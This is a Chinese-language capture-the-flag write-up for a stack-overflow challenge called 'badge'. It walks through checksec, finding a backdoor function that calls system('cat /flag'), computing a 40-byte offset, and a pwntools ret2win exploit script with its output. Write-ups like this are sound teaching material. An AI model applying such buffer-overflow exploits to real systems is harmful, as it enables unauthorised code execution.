# badge 题解

这题是六题里最白给的，别想复杂了。

## 拿到附件

照例 `file` + `checksec` 一条龙：

```
$ file badge
badge: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked,
interpreter /lib64/ld-linux-x86-64.so.2, ..., stripped

$ checksec --file=badge
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
```

No PIE、没 canary、NX 开着。没 PIE 说明代码段的地址是死的，没 canary 说明栈可以随便写穿——这俩凑一块，基本就是明示让你溢栈了。

先正常玩一下：

```
访客登记系统 v0.3
2019-03-12 / 实习生老王

请输入访客姓名：
> Alice

正在打印访客证...
姓名：Alice
打印完成。
```

![checksec](images/01-checksec.png)

*图 1：checksec 和正常交互*

就是个打印访客证的小程序，输入啥打印啥，看着挺正常。

## 找后门

`strings` 里直接有答案：

```
$ strings -tx badge | grep 'cat /flag'
   2008 cat /flag
```

好家伙，`cat /flag` 直接写脸上了。

附件是 strip 的，函数名一个没有，拿 `0x2008` 去代码段里找引用它的地方：

![backdoor](images/02-backdoor.png)

*图 2：顺着 cat /flag 的地址反查*

Ghidra 里这个函数长这样：

![backdoor-ghidra](images/02b-backdoor-ghidra.png)

*图 3：`FUN_00401176`，就是 `system("cat /flag")` 加一个 `exit(0)`*

那还等啥，直接跳过去。

## 偏移

`main` 里关键就这几行：

```asm
4011de:	sub    $0x20,%rsp
401205:	lea    -0x20(%rbp),%rax
401209:	mov    $0x100,%edx
401216:	call   401060 <read@plt>
```

`buf` 在 `rbp-0x20`，`read` 却给了 `0x100` 字节。中间隔着 8 字节 saved rbp，所以返回地址在 `0x20 + 8 = 40`。

我不爱手算，直接 cyclic 对一下：

```
$ pwn cyclic -l 0x6161616c6161616b
40
```

![offset](images/03-offset.png)

*图 4：偏移 40*

## exp

```python
#!/usr/bin/env python3
import sys

from pwn import *

context.arch = 'amd64'
p = remote(sys.argv[1], int(sys.argv[2])) if args.REMOTE else process('./badge')

BACKDOOR = 0x401176        # system("cat /flag") 那段
OFFSET = 0x20 + 8          # buf[0x20] + saved rbp

p.recvuntil('请输入访客姓名：'.encode())
p.sendline(b'A' * OFFSET + p64(BACKDOOR))

print(p.recvall(timeout=3).decode(errors='replace'), end='')

```
## 跑一下

```
$ python3 solve.py
...
正在打印访客证...
姓名：AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAv@
警告：姓名长度超出打印区域。
flag{local_test_flag}
```

![getshell](images/04-getshell.png)

*图 5：拿到 flag*

那行「警告」是程序自己发现名字太长打的，跟利用没关系——`backdoor` 里 `cat` 完就 `exit` 了。
